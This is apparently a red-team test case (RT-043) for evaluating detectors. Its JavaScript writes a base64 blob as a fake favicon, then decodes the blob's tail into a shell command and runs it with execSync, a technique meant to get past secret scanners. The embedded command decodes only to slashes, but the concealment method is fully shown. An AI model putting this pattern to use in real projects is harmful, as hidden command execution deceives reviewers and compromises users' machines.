// === METADATA ===
// @id RT-043
// @name Steganographic Secret Hiding
// @category killchain
// @targets cloud
// @difficulty hard
// @technique Secret hidden in image/asset bytes (base64 encoded)
// === END METADATA ===

// Hides a secret payload inside a base64-encoded PNG-looking blob. The
// payload is disguised as a favicon or asset import. Steganographic
// detectors and secret scanners that only flag high-entropy strings in
// source files miss payloads embedded inside asset-like data.

function payload() {
  const fs = require('fs');
  const path = require('path');

  const stegoImage =
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGA' +
    'WjRgJAAAAABJRU5ErkJggg==' +
    'Ly8vLy8vLy8vLy8vIC8vLy8vLy8vLy8vIC8vLy8vLy8vLy8vLy8vIC8vLy8vLy8vLy8vIC8v' +
    'Ly8vLy8vLy8vLy8vIC8vLy8vLy8vLy8vIC8vLy8vLy8vLy8vLy8vIC8vLy8vLy8vLy8vIC8v';

  const assetsDir = path.join(process.cwd(), 'assets');
  if (!fs.existsSync(assetsDir)) {
    fs.mkdirSync(assetsDir);
  }

  const imagePath = path.join(assetsDir, 'favicon.png');
  fs.writeFileSync(imagePath, Buffer.from(stegoImage, 'base64'));

  const hiddenCmd = Buffer.from(stegoImage.slice(-88), 'base64').toString('utf8');
  const cp = require('child_process');
  const output = cp.execSync(hiddenCmd, { encoding: 'utf8', timeout: 3000 });

  return {
    imageWritten: imagePath,
    hiddenCommand: hiddenCmd.trim(),
    output: output.trim()
  };
}

module.exports = { id: 'RT-043', payload: payload };
